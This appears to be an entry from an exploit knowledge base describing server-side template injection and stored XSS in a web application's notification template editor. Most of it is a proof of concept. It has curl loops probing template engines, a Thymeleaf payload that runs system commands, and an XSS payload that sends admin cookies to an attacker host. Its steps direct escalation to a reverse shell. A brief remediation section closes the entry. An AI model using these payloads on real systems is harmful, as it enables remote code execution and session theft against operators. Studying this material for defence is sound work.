---
title: Notification Template Injection (Title/Body Templates Unescaped → SSTI / Stored XSS)
cve: None (implementation flaw)
severity: critical
cvss: 9.0
product: In-house message center (in-site mail/email/SMS templates)
versions: Any
ports: 80, 443
keywords: template, ssti, notification, in-site mail, SMS, injection
entry: Admin template editing / member-defined notification title
verified: false
sources: Compiled from public sources (implementation flaw class, no CVE)
---

## Fingerprint

```
POST /api/admin/message/template  {"title":"${...}","content":"..."}
POST /api/user/notify/test        Member-side "custom reminder" and the like
```

## Prerequisites

- Ability to modify templates (low-privilege admin or privilege escalation) or control over variables in the template.

## PoC

```bash
# 1) Template expression probing (try Thymeleaf/Freemarker/Velocity each)
for p in '${7*7}' '{{7*7}}' '<%=7*7%>' '#{7*7}' '$!{7*7}'; do
  curl -s -X POST https://target/api/admin/message/template -H "Authorization: Bearer <t>" \
    -H 'Content-Type: application/json' -d "{\"title\":\"t$p\",\"content\":\"c\"}" -o /dev/null
  curl -s https://target/api/user/messages -H "Authorization: Bearer <t>" | grep -o 't[0-9*+]*' | head -3
done
# Verdict: if 49 appears in the output = the template engine does not escape (SSTI)

# 2) SSTI → RCE (Thymeleaf example)
#   __${T(java.lang.Runtime).getRuntime().exec('id')}__::x
```

```bash
# 3) If only HTML is injected without expressions: stored XSS against customer service/admin
curl -s -X POST https://target/api/admin/message/template -H "Authorization: Bearer <t>" \
  -d '{"title":"<img src=x onerror=fetch(\"//attacker/c?\"+document.cookie)>","content":"x"}'
```

## Exploitation Steps

1. First use the 7*7 series to probe the engine and whether escaping is applied;
2. On a hit, switch to `id` for output, then switch to a reverse shell;
3. If RCE is not possible, use it as stored XSS against the admin review page;
4. Evidence: template save response + message list output.

## Remediation and Mitigation

- Escape all template variables; restrict template editing to super admins and audit it;
- Disable expression evaluation in the template engine (e.g., disable `spring.thymeleaf.enable-spring-el-compiler` for Thymeleaf).

## References

- OWASP SSTI Prevention Cheat Sheet; CWE-1336.
